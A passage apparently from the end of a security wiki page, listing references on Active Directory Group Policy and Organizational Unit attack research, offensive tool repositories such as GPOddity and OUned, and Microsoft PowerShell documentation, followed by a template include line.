- [13] [OU having a laugh? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: exploiting hidden Organizational Units ACL attack vectors in Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulating legitimate Active Directory services on the network: the case of GPO exploitation](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU movement and inherited ACL abuse](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [SID filter as security boundary between domains? (Part 4) - GPO on site attack](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Site Unseen: Enumerating and Attacking Active Directory Sites](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Group Policy scope in Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
- [25] [Microsoft Learn - Import-GPO](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/import-gpo?view=windowsserver2025-ps)
- [26] [Securelist - Citrus ransomware](https://securelist.com/citrus-ransomware/121879)
{{#include ../../../banners/hacktricks-training.md}}
